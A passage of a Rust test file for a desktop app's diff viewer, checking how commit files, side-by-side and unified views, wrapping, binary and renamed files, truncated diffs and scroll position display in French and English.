
fn answer_file(h: &mut Harness<'_, App>, file: &str, text: String, truncated: bool) {
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-api".into(), file: file.into(), text, truncated, problem: None })]);
    steps(h, 3);
}

/// A commit of two files.
fn two_files() -> String {
    let store =
        "diff --git a/src/store.rs b/src/store.rs\nindex 1..2 100644\n--- a/src/store.rs\n+++ b/src/store.rs\n@@ -58,2 +58,3 @@ impl Store {\n fn expire()\n-one delete\n+in batches\n+and again\n";
    format!("{store}{}", diff_of("Cargo.toml", "+dashmap\n"))
}

#[test]
fn a_commit_unfolds_its_files_and_shows_them_all() {
    let dir = temp_dir("commit-files");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "Expire in batches", &["src/main.rs", "Cargo.toml"]);
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::ShowCommit { key: "p-api".into(), sha: sha.clone() }));
    assert!(h.query_by_label("Chargement du diff…").is_some());
    answer_commit(&mut h, &sha, "aaa", "Expire in batches", &two_files(), false);
    // Its files, apart from an uncommitted file of the same name.
    let first = widget_rect(&h, "Fichier du commit src/store.rs");
    assert!(first.min.y >= widget_rect(&h, "Commit Expire in batches").max.y && first.max.y <= widget_rect(&h, "Fichier du commit Cargo.toml").min.y);
    assert!(h.query_by_label("Fichier modifié Cargo.toml").is_some());
    // All of them are shown, each under its name, both numbers on each row.
    for label in ["Ligne 58   impl Store {", "fn expire()", "ligne 58, avant 58", "-one delete", "ligne 59 supprimée", "+in batches", "ligne 59 ajoutée", "+and again", "ligne 60 ajoutée"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    let (store, cargo) = (widget_rect(&h, "src/store.rs"), widget_rect(&h, "Cargo.toml"));
    assert!(store.max.y <= widget_rect(&h, "+in batches").min.y && widget_rect(&h, "+and again").max.y <= cargo.min.y && cargo.max.y <= widget_rect(&h, "+dashmap").min.y);
    let all = widget_rect(&h, "Tous les fichiers (2)");
    assert!(all.max.y <= first.min.y, "above its files");
    // The color fills the row: the text can be selected up to the edge of the panel.
    assert!(widget_rect(&h, "+in batches").max.x >= 1400.0 - 20.0);
}

#[test]
fn choosing_a_file_of_a_commit_shows_only_its_diff() {
    let dir = temp_dir("commit-choose");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "Expire in batches", &["src/main.rs"]);
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    answer_commit(&mut h, &sha, "aaa", "Expire in batches", &two_files(), false);
    let asked = h.state().agent_sent().len();
    h.get_by_label("Fichier du commit Cargo.toml").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("+dashmap").is_some() && h.query_by_label("+in batches").is_none());
    // The whole commit again, then that file.
    h.get_by_label("Tous les fichiers (2)").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("+dashmap").is_some() && h.query_by_label("+in batches").is_some());
    h.get_by_label("Fichier du commit Cargo.toml").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("+in batches").is_none());
    assert_eq!(h.state().agent_sent().len(), asked, "already there: nothing asked again");
    // Files written meanwhile do not move the choice.
    send_commit(&mut h, "Expire in batches", &["src/new.rs", "src/main.rs"], 1);
    steps(&mut h, 3);
    assert!(h.query_by_label("+dashmap").is_some());
    // Back to an uncommitted file: the commit folds.
    h.get_by_label("Fichier modifié src/main.rs").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Fichier du commit Cargo.toml").is_none());
}

/// A commit of `n` files of ten lines, `extra` after them.
fn many_files(n: usize, extra: &str) -> String {
    let files: String = (0..n)
        .map(|f| {
            let lines: String = (0..10).map(|i| format!("+file {f} line {i}{}\n", if i % 3 == 0 { " some words".repeat(25) } else { String::new() })).collect();
            diff_of(&format!("src/f{f}.rs"), &lines)
        })
        .collect();
    format!("{files}{extra}")
}

#[test]
fn a_commit_of_hundreds_of_files_is_read_to_its_end_and_keeps_its_place() {
    let dir = temp_dir("commit-hundreds");
    let mut h = harness_in(&dir, Lang::En);
    let sha = commit_open(&mut h, "Move everything", &["src/main.rs"]);
    h.get_by_label("Commit Move everything").click();
    steps(&mut h, 3);
    let last = "diff --git a/old.png b/new.png\nsimilarity index 90%\nrename from old.png\nrename to new.png\nBinary files a/old.png and b/new.png differ\n";
    answer_commit(&mut h, &sha, "aaa", "Move everything", &many_files(400, last), false);
    assert!(h.query_by_label("All files (401)").is_some() && h.query_by_label("+file 0 line 1").is_some());
    assert!(h.query_by_label("src/f30.rs").is_none(), "only the rows in view are drawn");
    let over = widget_rect(&h, "+file 0 line 1").left_center() + Vec2::new(5.0, 0.0);
    // In the middle, the file read stays in view through every way to show it.
    wheel_at(&mut h, over, -30_000.0);
    let names = |h: &Harness<'_, App>| (0..400_usize).filter(|f| (0..10).any(|i| i % 3 != 0 && h.query_by_label(&format!("+file {f} line {i}")).is_some())).collect::<Vec<_>>();
    let read = names(&h)[0];
    assert!((20..390).contains(&read), "in the middle: {read}");
    for option in ["Wrap", "Side by side", "Wrap", "Unified"] {
        h.get_by_label(option).click();
        steps(&mut h, 5);
        assert!(names(&h)[0].abs_diff(read) <= 1, "{option}: {:?} vs {read}", names(&h));
    }
    // The same commit told again changes nothing.
    answer_commit(&mut h, &sha, "aaa", "Move everything", &many_files(400, last), false);
    assert_eq!(names(&h)[0], read);
    // Its last file is a renamed binary.
    wheel_at(&mut h, over, -1_000_000.0);
    let name = widget_rect(&h, "old.png → new.png");
    assert!(name.max.y <= widget_rect(&h, "Renamed from old.png.").min.y && widget_rect(&h, "Binary file: its content is not shown.").max.y <= 900.0);
    // A file alone, then the whole again: each from its top.
    h.get_by_label("File of the commit src/f1.rs").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("+file 1 line 1").is_some() && h.query_by_label("src/f2.rs").is_none());
    h.get_by_label("All files (401)").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("src/f0.rs").is_some() && h.query_by_label("+file 0 line 1").is_some());
}

#[test]
fn a_whole_commit_fits_a_narrow_window() {
    for (lang, all, file) in [(Lang::Fr, "Tous les fichiers (3)", "Fichier du commit"), (Lang::En, "All files (3)", "File of the commit")] {
        let dir = temp_dir(&format!("commit-narrow-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let sha = commit_open(&mut h, "Expire in batches", &["src/main.rs"]);
        let long = format!("src/{}mod.rs", "a_very_long_folder_name/".repeat(8));
        h.get_by_label("Commit Expire in batches").click();
        steps(&mut h, 3);
        answer_commit(&mut h, &sha, "aaa", "Expire in batches", &format!("{}{}", diff_of(&long, "-was\n+is\n"), two_files()), false);
        h.get_by_label(i18n::t().side_by_side).click();
        steps(&mut h, 3);
        h.get_by_label(i18n::t().wrap).click();
        // Side by side, then too narrow for it.
        for width in [1_400.0, 756.0, 755.0, 640.0] {
            // High enough for the name to wrap and the other files to stay in view.
            h.set_size(Vec2::new(width, 1_800.0));
            steps(&mut h, 6);
            let (name, first) = (widget_rect(&h, &long), widget_rect(&h, "-was"));
            assert!(name.max.x <= width && name.max.y <= first.min.y, "{lang:?} {width}: {name:?} {first:?}");
            let store = widget_rect(&h, "src/store.rs");
            assert!(widget_rect(&h, "+is").max.y <= store.min.y && store.max.y <= widget_rect(&h, "-one delete").min.y, "{lang:?} {width}");
            assert_eq!(widget_rect(&h, "+is").min.y == first.min.y, width >= 756.0, "{lang:?} {width}: both sides only with the room for them");
            let row = widget_rect(&h, all);
            assert!(row.max.x <= name.min.x && row.max.y <= widget_rect(&h, &format!("{file} src/store.rs")).min.y, "{lang:?} {width}: {row:?}");
        }
        h.get_by_label(&format!("{file} Cargo.toml")).click();
        steps(&mut h, 3);
        assert!(h.query_by_label("+dashmap").is_some() && h.query_by_label("+is").is_none());
        h.get_by_label(all).click();
        steps(&mut h, 3);
        assert!(h.query_by_label("+is").is_some(), "{lang:?}: the whole again");
    }
}

#[test]
fn a_commit_of_one_file_has_no_row_for_all_of_them() {
    let dir = temp_dir("commit-one-file");
    let mut h = harness_in(&dir, Lang::En);
    let sha = commit_open(&mut h, "Add a crate", &["src/main.rs"]);
    h.get_by_label("Commit Add a crate").click();
    steps(&mut h, 3);
    answer_commit(&mut h, &sha, "aaa", "Add a crate", &diff_of("Cargo.toml", "+dashmap\n"), false);
    assert!(h.query_by_label("+dashmap").is_some() && h.query_by_label("File of the commit Cargo.toml").is_some());
    assert!(h.query_by_label_contains("All files").is_none() && h.query_all_by_label("Cargo.toml").count() == 1, "its name is above the diff already");
    // Cut, others may follow it: it is one of them.
    answer_commit(&mut h, &sha, "aaa", "Add a crate", &diff_of("Cargo.toml", "+dash"), true);
    assert!(h.query_by_label("All files").is_some() && h.query_by_label("Cargo.toml").is_some());
    assert!(h.query_by_label("This diff is too large: it is cut here.").is_some());
}

#[test]
fn a_commit_lost_with_the_agent_is_asked_again() {
    let dir = temp_dir("commit-lost");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "Expire in batches", &["src/main.rs"]);
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    let ask = protocol::AgentCmd::ShowCommit { key: "p-api".into(), sha: sha.clone() };
    let asked = |h: &Harness<'_, App>| h.state().agent_sent().iter().filter(|c| **c == ask).count();
    assert_eq!(asked(&h), 1);
    h.state_mut().dispatch(vec![Event::AgentLost]);
    agent_hello(&mut h);
    steps(&mut h, 3);
    send_commit(&mut h, "Expire in batches", &["src/main.rs"], 60);
    assert_eq!(asked(&h), 2);
    answer_commit(&mut h, &sha, "aaa", "Expire in batches", &two_files(), false);
    assert!(h.query_by_label("+dashmap").is_some());
    // Answered: not asked again.
    h.state_mut().dispatch(vec![Event::AgentLost]);
    agent_hello(&mut h);
    steps(&mut h, 3);
    send_commit(&mut h, "Expire in batches", &["src/main.rs"], 60);
    assert_eq!(asked(&h), 2);
}

#[test]
fn all_files_clicked_again_keeps_the_place_read() {
    let dir = temp_dir("commit-place");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "Expire in batches", &["src/main.rs"]);
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    answer_commit(&mut h, &sha, "aaa", "Expire in batches", &format!("{}{}", diff_of("a.rs", &long_lines(300, 1)), two_files()), false);
    let over = widget_rect(&h, "line 2").left_center() + Vec2::new(5.0, 0.0);
    wheel_at(&mut h, over, -2_000.0);
    let line = first_line(&h);
    assert!(line > 50, "{line}");
    h.get_by_label("Tous les fichiers (3)").click();
    steps(&mut h, 3);
    assert_eq!(first_line(&h), line);
}

#[test]
fn five_files_then_show_all_keeps_commits_in_view() {
    for (lang, all, fewer, file) in [(Lang::Fr, "Tout afficher (9)", "Afficher moins", "Fichier modifié"), (Lang::En, "Show all 9", "Show fewer", "Modified file")] {
        let dir = temp_dir(&format!("five-files-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let names: Vec<String> = (1..=9).map(|n| format!("src/f{n}.rs")).collect();
        let names: Vec<&str> = names.iter().map(String::as_str).collect();
        commit_open(&mut h, "Older work", &names);
        let shown = |h: &Harness<'_, App>| (1..=12).filter(|n| h.query_by_label(&format!("{file} src/f{n}.rs")).is_some()).collect::<Vec<_>>();
        assert_eq!(shown(&h), [1, 2, 3, 4, 5]);
        assert!(widget_rect(&h, "Commit Older work").max.y < 856.0, "the commits stay in view");
        h.get_by_label(all).click();
        steps(&mut h, 3);
        assert_eq!(shown(&h), [1, 2, 3, 4, 5, 6, 7, 8, 9]);
        h.get_by_label(&format!("{file} src/f8.rs")).click();
        steps(&mut h, 3);
        h.get_by_label(fewer).click();
        steps(&mut h, 3);
        assert_eq!(shown(&h), [1, 2, 3, 4, 5, 8], "the chosen one stays in the list");
        assert!(h.query_by_label(all).is_some());
        // A file appears first: the choice stays.
        send_commit(&mut h, "Older work", &[&["src/f12.rs"], &names[..]].concat(), 1);
        assert_eq!(shown(&h), [1, 2, 3, 4, 8, 12]);
        assert_eq!(h.state().changes.selected("p-api"), Some("src/f8.rs"));
    }
}

#[test]
fn a_binary_says_so() {
    let dir = temp_dir("diff-binary");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "New logo", &["logo.png"]);
    answer_file(&mut h, "logo.png", "diff --git a/logo.png b/logo.png\nindex 1..2 100644\nBinary files a/logo.png and b/logo.png differ\n".into(), false);
    let said = "Fichier binaire : son contenu n'est pas montré.";
    assert!(h.query_by_label(said).is_some());
    // In a commit too, next to a rename, a new permission and a resolved conflict.
    h.get_by_label("Commit New logo").click();
    steps(&mut h, 3);
    let patch = "diff --git a/a.png b/a.png\nnew file mode 100644\nBinary files /dev/null and b/a.png differ\ndiff --git a/old.rs b/new.rs\nsimilarity index 100%\nrename from old.rs\nrename to new.rs\ndiff --git a/run.sh b/run.sh\nold mode 100644\nnew mode 100755\ndiff --cc both.rs\nindex 1,2..3\n@@@ -1,1 -1,1 +1,1 @@@\n- M\n -S\n++R\n";
    answer_commit(&mut h, &sha, "aaa bbb", "New logo", patch, false);
    assert!(h.query_by_label("Nouveau fichier.").is_some() && h.query_by_label(said).is_some() && h.query_by_label("bin").is_none());
    for (file, text) in [
        ("new.rs", "Renommé (avant : old.rs), rien d'autre n'a changé."),
        ("run.sh", "Permissions changées de 100644 à 100755."),
        ("both.rs", "Ce merge a résolu des conflits dans ce fichier. Il est comparé aux deux branches à la fois ; les numéros de ligne sont ceux du résultat."),
    ] {
        h.get_by_label(&format!("Fichier du commit {file}")).click();
        steps(&mut h, 3);
        assert!(h.query_by_label(text).is_some(), "{file}");
    }
}

#[test]
fn a_cut_diff_says_so() {
    let dir = temp_dir("diff-cut");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "Big one", &["src/main.rs"]);
    answer_file(&mut h, "src/main.rs", "diff --git a/src/main.rs b/src/main.rs\n@@ -10,900 +10,900 @@\n a\n-b\n+c".into(), true);
    let cut = "Ce diff est trop gros : il est coupé ici.";
    assert!(h.query_by_label(cut).is_some() && h.query_by_label("ligne 11 ajoutée").is_some() && h.query_by_label("ligne 11 supprimée").is_some());
    h.get_by_label("Commit Big one").click();
    steps(&mut h, 3);
    answer_commit(&mut h, &sha, "aaa", "Big one", &two_files().replace("+dashmap\n", "+dash"), true);
    // The list says that files are missing (how many is not known), the last one that it is cut.
    let missing = "Ce commit est trop gros : les fichiers après celui-ci manquent.";
    assert!(h.query_by_label("Tous les fichiers").is_some() && h.query_by_label(missing).is_some());
    assert!(widget_rect(&h, cut).min.y >= widget_rect(&h, "+dash").max.y, "at its end");
    h.get_by_label("Fichier du commit src/store.rs").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(cut).is_none(), "this one is whole");
    h.get_by_label("Fichier du commit Cargo.toml").click();
    steps(&mut h, 3);
    assert!(h.query_by_label(cut).is_some() && h.query_by_label("+dash").is_some());
}

#[test]
fn a_commit_shows_its_whole_message_and_author() {
    let dir = temp_dir("commit-message");
    let mut h = harness_in(&dir, Lang::En);
    let sha = commit_open(&mut h, "Expire in batches", &["src/main.rs"]);
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    let body = "A single delete held the table.\n\n- by 1000\ndiff --git a/x b/x";
    answer_commit(&mut h, &sha, "aaa", &format!("Expire in batches\n\n{body}"), &two_files(), false);
    let message = widget_rect(&h, body);
    assert!(message.max.y <= widget_rect(&h, "File of the commit src/store.rs").min.y, "above its files");
    assert!(h.query_by_label("Commit 3f9c2a1, Robin Lee, 1 h ago").is_some() && h.query_by_label("All files (2)").is_some());
    assert!(
        h.query_by_label("Line 58   impl Store {").is_some()
            && h.query_by_label("added line 59").is_some()
            && h.query_by_label("removed line 59").is_some()
            && h.query_by_label("line 58, was 58").is_some()
    );
    // A long message leaves room for the files; a summary too long for its row shows whole too.
    // (The next files are a scroll away, under "All files".)
    let long = format!("{}\n\n{}", "long summary ".repeat(8).trim_end(), "line\n".repeat(100).trim_end());
    answer_commit(&mut h, &sha, "aaa", &long, &two_files(), false);
    assert!(widget_rect(&h, "File of the commit src/store.rs").max.y < 856.0);
    // Unfolded under many files: the list scrolls to its files.
    let many: Vec<String> = (0..9).map(|n| format!("src/f{n}.rs")).collect();
    send_commit(&mut h, "Expire in batches", &many.iter().map(String::as_str).collect::<Vec<_>>(), 60);
    h.get_by_label("Modified file src/f0.rs").click();
    steps(&mut h, 3);
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    answer_commit(&mut h, &sha, "aaa", "Expire in batches", &two_files(), false);
    steps(&mut h, 40);
    assert!(widget_rect(&h, "File of the commit Cargo.toml").max.y <= 856.0, "{:?}", widget_rect(&h, "File of the commit Cargo.toml"));
}

#[test]
fn a_clean_merge_says_so() {
    for (lang, merge, commit) in [
        (Lang::Fr, "Ce merge n'a rien changé par lui-même.", "Ce commit n'a changé aucun fichier par lui-même."),
        (Lang::En, "This merge changed nothing by itself.", "This commit changed no file by itself."),
    ] {
        let dir = temp_dir(&format!("clean-merge-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let sha = commit_open(&mut h, "Merge branch 'feat'", &[]);
        answer_commit(&mut h, &sha, "aaa bbb", "Merge branch 'feat'\n\nWhy it was merged", "", false);
        assert!(h.query_by_label(merge).is_some() && h.query_by_label("Why it was merged").is_some());
        // Neither a merge, nor known to be one (an older agent does not say).
        answer_commit(&mut h, &sha, "aaa", "Merge branch 'feat'", "", false);
        assert!(h.query_by_label(merge).is_none() && h.query_by_label(commit).is_some());
        let old = format!("commit {sha}\nAuthor: R <r@example.com>\nDate:   2026-01-02 03:04\n\n    Merge branch 'feat'\n");
        answer_file(&mut h, &sha, old, false);
        assert!(h.query_by_label(merge).is_none() && h.query_by_label(commit).is_some());
    }
}

#[test]
fn follow_still_shows_the_last_touched_file() {
    let dir = temp_dir("follow-commit");
    let mut h = harness(&dir);
    let sha = commit_open(&mut h, "Expire in batches", &["src/a.rs", "src/b.rs"]);
    assert_eq!(h.state().changes.selected("p-api"), Some("src/a.rs"));
    // Choosing a file of a commit stops following.
    h.get_by_label("Commit Expire in batches").click();
    steps(&mut h, 3);
    answer_commit(&mut h, &sha, "aaa", "Expire in batches", &two_files(), false);
    h.get_by_label("Fichier du commit Cargo.toml").click();
    steps(&mut h, 3);
    send_commit(&mut h, "Expire in batches", &["src/b.rs", "src/a.rs"], 5);
    assert!(h.query_by_label("+dashmap").is_some() && !h.state().changes.follow);
    // Followed again: the last touched file, then the next one, beyond the five listed.
    h.get_by_label("Suivre").click();
    steps(&mut h, 3);
    assert_eq!(h.state().changes.selected("p-api"), Some("src/b.rs"));
    send_commit(&mut h, "Expire in batches", &["src/c.rs", "src/b.rs"], 1);
    assert_eq!(h.state().changes.selected("p-api"), Some("src/c.rs"));
    assert_eq!(diff_requests(&h).last().map(String::as_str), Some("src/c.rs"));
}

/// `n` lines, every third one long, from line 1.
fn long_lines(n: usize, start: usize) -> String {
    (start..start + n).map(|i| format!(" line {i}{}\n", " some words".repeat(if i.is_multiple_of(3) { 25 } else { 0 }))).collect()
}

/// The first line of `long_lines` in view.
fn first_line(h: &Harness<'_, App>) -> usize {
    (1..2000_usize).find(|i| h.query_by_label(&format!("line {i}{}", " some words".repeat(if i.is_multiple_of(3) { 25 } else { 0 }))).is_some()).expect("a line in view")
}

#[test]
fn wrap_keeps_the_line_in_view() {
    let dir = temp_dir("wrap-line");
    let mut h = harness_in(&dir, Lang::En);
    changes_open(&mut h, &long_lines(900, 1));
    let over = h.get_by_label("line 1").rect().left_center() + Vec2::new(5.0, 0.0);
    wheel_at(&mut h, over, -9_000.0);
    let line = first_line(&h);
    assert!(line > 100, "{line}");
    for _ in 0..4 {
        h.get_by_label("Wrap").click();
        steps(&mut h, 5);
        assert!(first_line(&h).abs_diff(line) <= 1, "{} vs {line}", first_line(&h));
    }
    // Wrapped, then narrower: every row moves, not the line.
    h.get_by_label("Wrap").click();
    steps(&mut h, 5);
    let split = widget_rect(&h, SPLIT_EN).center();
    drag(&mut h, split, split + Vec2::new(300.0, 0.0));
    steps(&mut h, 3);
    assert!(first_line(&h).abs_diff(line) <= 1, "{} vs {line}", first_line(&h));
}

#[test]
fn a_diff_refreshed_while_being_read_does_not_jump() {
    let dir = temp_dir("refresh-line");
    let mut h = harness(&dir);
    changes_open(&mut h, &long_lines(900, 1));
    // Reading by hand: the file is chosen, then written again, 40 lines added above.
    h.get_by_label("Fichier modifié src/main.rs").click();
    steps(&mut h, 3);
    let over = h.get_by_label("line 1").rect().left_center() + Vec2::new(5.0, 0.0);
    wheel_at(&mut h, over, -5_000.0);
    let line = first_line(&h);
    let label = format!("line {}", line + 1 + usize::from((line + 1).is_multiple_of(3)));
    let y = widget_rect(&h, &label).min.y;
    let now = tcanvas::shell::world::unix_now();
    h.state_mut().dispatch(vec![Event::Agent(changes("p-api", &[("src/main.rs", now), ("src/old.rs", now - 600)]))]);
    steps(&mut h, 3);
    assert_eq!(first_line(&h), line, "the lines stay until the new ones come");
    let added: String = (0..40).map(|i| format!("+added {i}\n")).collect();
    answer_file(&mut h, "src/main.rs", diff_of("src/main.rs", &format!("{added}{}", long_lines(900, 1))), false);
    assert!((widget_rect(&h, &label).min.y - y).abs() < 1.0, "{label}: {y} -> {:?}", widget_rect(&h, &label));
    // Another file starts at its top.
    h.get_by_label("Fichier modifié src/old.rs").click();
    steps(&mut h, 3);
    answer_file(&mut h, "src/old.rs", diff_of("src/old.rs", &long_lines(900, 1)), false);
    assert_eq!(first_line(&h), 1);
}

// --- Changes: side by side -------------------------------------------------------------------

/// Lines 1 to `n`, each tenth one changed, and after line 300 a run of 40 removed and 5 added ones.
fn changed_lines(n: usize) -> String {
    let mut out = String::new();
    for i in 1..=n {
        match i {
            300 => {
                out.extend((0..40).map(|k| format!("-gone {k}\n")));
                out.extend((0..5).map(|k| format!("+came {k}\n")));
            }
            _ if i.is_multiple_of(10) => out.push_str(&format!("-was {i}\n+now {i}{}\n", " some words".repeat(20))),
            _ => out.push_str(&format!(" line {i}\n")),
        }
    }
    out
}

/// The first unchanged line in view, and where it is.
fn first_kept(h: &Harness<'_, App>) -> (usize, f32) {
    (1..2000_usize).find_map(|i| Some((i, h.query_all_by_label(&format!("line {i}")).next()?.rect().min.y))).expect("a line in view")
}

/// Where the diff starts, left of its numbers.
fn diff_left(h: &Harness<'_, App>, split: &str) -> f32 {
    widget_rect(h, split).min.x + 2.0
}

#[test]
fn side_by_side_is_kept_after_a_restart() {
    for (lang, unified, sides, before, after) in [(Lang::Fr, "Unifié", "Côte à côte", "ligne 1 avant", "ligne 1 après"), (Lang::En, "Unified", "Side by side", "line 1 before", "line 1 after")] {
        let dir = temp_dir(&format!("sides-{lang:?}"));
        let diff = " kept\n-old\n+new\n+more\n";
        {
            let mut h = harness_in(&dir, lang);
            changes_open(&mut h, diff);
            assert!(widget_rect(&h, "+new").min.y > widget_rect(&h, "-old").min.y, "one column at first");
            h.get_by_label(sides).click();
            steps(&mut h, 3);
            h.state_mut().save_now();
        }
        let mut h = harness_in(&dir, lang);
        changes_open(&mut h, diff);
        let (old, new) = (widget_rect(&h, "-old"), widget_rect(&h, "+new"));
        assert!(old.min.y == new.min.y && old.max.x < new.min.x, "a change of one line is one row: {old:?} {new:?}");
        assert!(widget_rect(&h, before).max.x < widget_rect(&h, after).min.x, "{lang:?}");
        assert_eq!(h.query_all_by_label("kept").count(), 2, "on both sides");
        h.get_by_label(unified).click();
        steps(&mut h, 3);
        assert!(!h.state().world.diff_side_by_side && h.query_by_label(after).is_none());
    }
}

#[test]
fn switching_keeps_the_line_in_view() {
    let dir = temp_dir("sides-line");
    let mut h = harness_in(&dir, Lang::En);
    changes_open(&mut h, &changed_lines(900));
    let over = widget_rect(&h, "line 1").left_center() + Vec2::new(5.0, 0.0);
    // Further and further, then at the very end.
    for wheel in [-3_000.0, -4_000.0, -9_000.0, -1_000_000.0] {
        wheel_at(&mut h, over, wheel);
        let (line, _) = first_kept(&h);
        assert!(line > 100, "{line}");
        for button in ["Side by side", "Wrap", "Unified", "Side by side", "Wrap", "Unified"] {
            h.get_by_label(button).click();
            steps(&mut h, 5);
            assert!(h.query_all_by_label(&format!("line {line}")).next().is_some(), "{button}: line {line} left, {:?} now", first_kept(&h));
        }
        assert_eq!(first_kept(&h).0, line, "back where it was");
    }
}

#[test]
fn a_diff_side_by_side_stays_in_place_when_refreshed_or_resized() {
    let dir = temp_dir("sides-refresh");
    let mut h = harness_in(&dir, Lang::En);
    changes_open(&mut h, &changed_lines(900));
    for button in ["Modified file src/main.rs", "Side by side", "Wrap"] {
        h.get_by_label(button).click();
        steps(&mut h, 3);
    }
    let over = widget_rect(&h, "line 1 before").right_center() + Vec2::new(30.0, 0.0);
    wheel_at(&mut h, over, -5_000.0);
    let (line, y) = first_kept(&h);
    assert!(line > 100, "{line}");
    // 40 lines added above.
    let added: String = (0..40).map(|i| format!("+added {i}\n")).collect();
    answer_file(&mut h, "src/main.rs", diff_of("src/main.rs", &format!("{added}{}", changed_lines(900))), false);
    let (now, at) = first_kept(&h);
    assert!(now == line && (at - y).abs() < 1.0, "line {line} at {y}, then {now} at {at}");
    // The window narrower and narrower, past the width for both sides, and back.
    for width in [1_100.0, 800.0, 740.0, 700.0, 800.0, 1_400.0] {
        h.set_size(Vec2::new(width, 900.0));
        steps(&mut h, 5);
        assert_eq!(h.query_by_label(&format!("line {line} before")).is_some(), width > 756.0, "both sides show from 700 points on: {width}");
        assert!(h.query_all_by_label(&format!("line {line}")).next().is_some(), "{width}: line {line} left, {:?} now", first_kept(&h));
    }
    assert!(first_kept(&h).0.abs_diff(line) <= 1, "{line}, then {:?}", first_kept(&h));
}

#[test]
fn each_side_scrolls_with_the_other() {
    let dir = temp_dir("sides-scroll");
    let mut h = harness_in(&dir, Lang::En);
    let long = format!("-{}\n+short\n", "x".repeat(2000));
    changes_open(&mut h, &format!("{long}{}", changed_lines(400)));
    h.get_by_label("Side by side").click();
    steps(&mut h, 3);
    let rects = |h: &Harness<'_, App>, label: &str| h.query_all_by_label(label).map(|n| n.rect()).collect::<Vec<_>>();
    let before = rects(&h, "line 2");
    assert_eq!(before.len(), 2);
    let numbers = ["line 3 before", "line 3 after"].map(|l| widget_rect(&h, l));
    // Sideways over the left one: both texts move as much, the numbers do not.
    h.event(egui::Event::PointerMoved(before[0].left_center() + Vec2::new(5.0, 0.0)));
    h.step();
    h.event(egui::Event::MouseWheel {
        unit: egui::MouseWheelUnit::Point,
        delta: Vec2::new(-300.0, 0.0),
        modifiers: Modifiers::NONE,
        phase: egui::TouchPhase::Move,
        source: egui::MouseWheelSource::Wheel,
    });
    steps(&mut h, 40);
    let moved = rects(&h, "line 2");
    assert!(moved[0].min.x < before[0].min.x - 250.0 && (moved[0].min.x - before[0].min.x - moved[1].min.x + before[1].min.x).abs() < 0.5, "{before:?} -> {moved:?}");
    assert_eq!(["line 3 before", "line 3 after"].map(|l| widget_rect(&h, l)), numbers);
    // Down, over either one: every line faces itself.
    for over in before {
        wheel_at(&mut h, over.left_center() + Vec2::new(5.0, 0.0), -2_000.0);
        let (line, _) = first_kept(&h);
        assert!(line > 50, "{line}");
        let pair = rects(&h, &format!("line {line}"));
        assert!(pair.len() == 2 && pair[0].min.y == pair[1].min.y, "{pair:?}");
    }
}

#[test]
fn a_drawer_under_700_points_shows_unified() {
    let reason = [
        (Lang::Fr, "Unifié", "Côte à côte", SPLIT_FR, "Le panneau est trop étroit pour deux colonnes. Votre choix est gardé pour quand la fenêtre sera plus large."),
        (Lang::En, "Unified", "Side by side", SPLIT_EN, "The panel is too narrow for two columns. Your choice is kept for when the window is wider."),
    ];
    for (lang, unified, sides, split, why) in reason {
        let dir = temp_dir(&format!("sides-narrow-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        changes_open(&mut h, "-old\n+new\n");
        h.get_by_label(sides).click();
        steps(&mut h, 3);
        // The rail is collapsed there, 56 points wide: the drawer is 699 then 700 points wide.
        h.set_size(Vec2::new(755.0, 900.0));
        steps(&mut h, 4);
        assert!(disabled(&h.get_by_label(sides)) && disabled(&h.get_by_label(unified)));
        assert!(widget_rect(&h, "+new").min.y > widget_rect(&h, "-old").min.y, "one column");
        assert!((diff_left(&h, split) - 56.0 - 344.0).abs() < 3.0, "the list keeps its width");
        h.get_by_label(sides).hover();
        steps(&mut h, 60);
        assert!(h.query_by_label(why).is_some(), "{lang:?}: says why");
        h.get_by_label(sides).click();
        steps(&mut h, 3);
        assert!(h.state().world.diff_side_by_side, "the choice is kept");
        h.set_size(Vec2::new(756.0, 900.0));
        steps(&mut h, 4);
        assert!(!disabled(&h.get_by_label(sides)));
        assert_eq!(widget_rect(&h, "+new").min.y, widget_rect(&h, "-old").min.y);
        assert!((diff_left(&h, split) - 56.0 - 220.0).abs() < 3.0, "the list gives way to both sides: {}", diff_left(&h, split));
        // The list is narrow there: its switch is on two lines, each text whole.
        let modes = [i18n::t().review_mode_working, i18n::t().review_mode_review].map(|mode| widget_rect(&h, mode));
        assert!(modes.iter().all(|r| r.height() < 30.0 && r.max.x < diff_left(&h, split)), "{modes:?}");
        // Every option stays in the window, the smallest one included.
        for width in [1_400.0, 756.0, 640.0] {
            h.set_size(Vec2::new(width, 900.0));
            steps(&mut h, 4);
            for option in [unified, sides, i18n::t().wrap, i18n::t().follow] {
                let r = widget_rect(&h, option);
                assert!(r.max.x <= width && r.min.x > diff_left(&h, split), "{width}: {option} {r:?}");
            }
        }
    }
}

#[test]
fn files_of_every_kind_show_side_by_side() {
    let dir = temp_dir("sides-kinds");
    let mut h = harness_in(&dir, Lang::En);
    let sha = commit_open(&mut h, "Many things", &["src/main.rs"]);
    h.get_by_label("Side by side").click();
    h.get_by_label("Commit Many things").click();
    steps(&mut h, 3);
